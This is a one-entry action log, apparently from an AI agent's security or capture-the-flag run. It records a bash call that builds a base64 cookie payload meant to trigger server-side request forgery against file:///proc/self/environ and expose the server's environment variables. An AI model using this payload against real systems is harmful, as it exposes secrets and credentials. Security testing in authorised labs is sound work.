# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 输出base64(JSON)书签cookie，随后注入/list观察SSRF回显","directly_call_identifier":"gen_ssrf_bookmark_cookie","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 -c \"import base64,json; print(base64.b64encode(json.dumps([{'name':'pwn','url':'file:///proc/self/environ'}]).encode()).decode())\"","timeout":10}}
```

